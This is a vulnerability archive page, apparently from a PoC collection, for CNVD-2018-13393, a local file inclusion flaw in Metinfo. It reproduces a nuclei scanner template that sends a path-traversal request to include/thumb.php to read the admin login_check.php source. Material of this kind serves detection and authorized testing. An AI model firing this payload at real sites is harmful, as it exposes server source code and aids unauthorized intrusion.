---
title: 'CNVD-2018-13393: Metinfo - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: metinfo
product: Metinfo
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2018/CNVD-2018-13393.yaml
biupoc_url: https://poc.biu.life/ti/i1IECjCqiny0761KXLmVT7dEC4dgvyprw6Ltu2e95vnBHrJGEYM3Gz-5EVb5qAr9bZqSik8BlLZE9lNi8YDa_ApYq7nCEho
references:
- https://nvd.nist.gov/vuln/detail/CVE-2018-13393
- https://github.com/chaitin/xray/issues/1055
- https://github.com/KeepHowling/all_freaking_nuclei_templates/blob/main/CNVD-2018-13393.yaml
- https://s4e.io/tools/metinfo-local-file-inclusion-cnvd-2018-13393
- https://avd.aliyun.com/detail?id=AVD-2021-907672
- https://paper.seebug.org/676/
---

# CNVD-2018-13393: Metinfo - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/i1IECjCqiny0761KXLmVT7dEC4dgvyprw6Ltu2e95vnBHrJGEYM3Gz-5EVb5qAr9bZqSik8BlLZE9lNi8YDa_ApYq7nCEho) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Metinfo
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Metinfo is susceptible to local file inclusion.

## PoC

```yaml
id: CNVD-2018-13393

info:
  name: Metinfo - Local File Inclusion
  author: ritikchaddha
  severity: high
  description: Metinfo is susceptible to local file inclusion.
  reference:
    - https://paper.seebug.org/676/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N
    cvss-score: 8.6
    cwe-id: CWE-22
  metadata:
    max-request: 1
  tags: cnvd2018,cnvd,metinfo,cvnd2018,lfi,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/include/thumb.php?dir=http\..\admin\login\login_check.php'

    host-redirects: true
    max-redirects: 2

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "<?php"
          - "login_met_cookie($metinfo_admin_name);"
        condition: and
# digest: 490a004630440220355b8b9a858cbe7d2332a037563a7d4710e4837de8b9eefee8429267b0e904f202205a167c0ec395423393be593886541e50268ab496ee1273a1c6fa389abc03c3db:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnvd-2018-13393-metinfo-local-file-inclusion.yaml`](../../pocs/2025/2025_cnvd-2018-13393-metinfo-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2018/CNVD-2018-13393.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2018-13393
- https://github.com/chaitin/xray/issues/1055
- https://github.com/KeepHowling/all_freaking_nuclei_templates/blob/main/CNVD-2018-13393.yaml
- https://s4e.io/tools/metinfo-local-file-inclusion-cnvd-2018-13393
- https://avd.aliyun.com/detail?id=AVD-2021-907672
- https://paper.seebug.org/676/
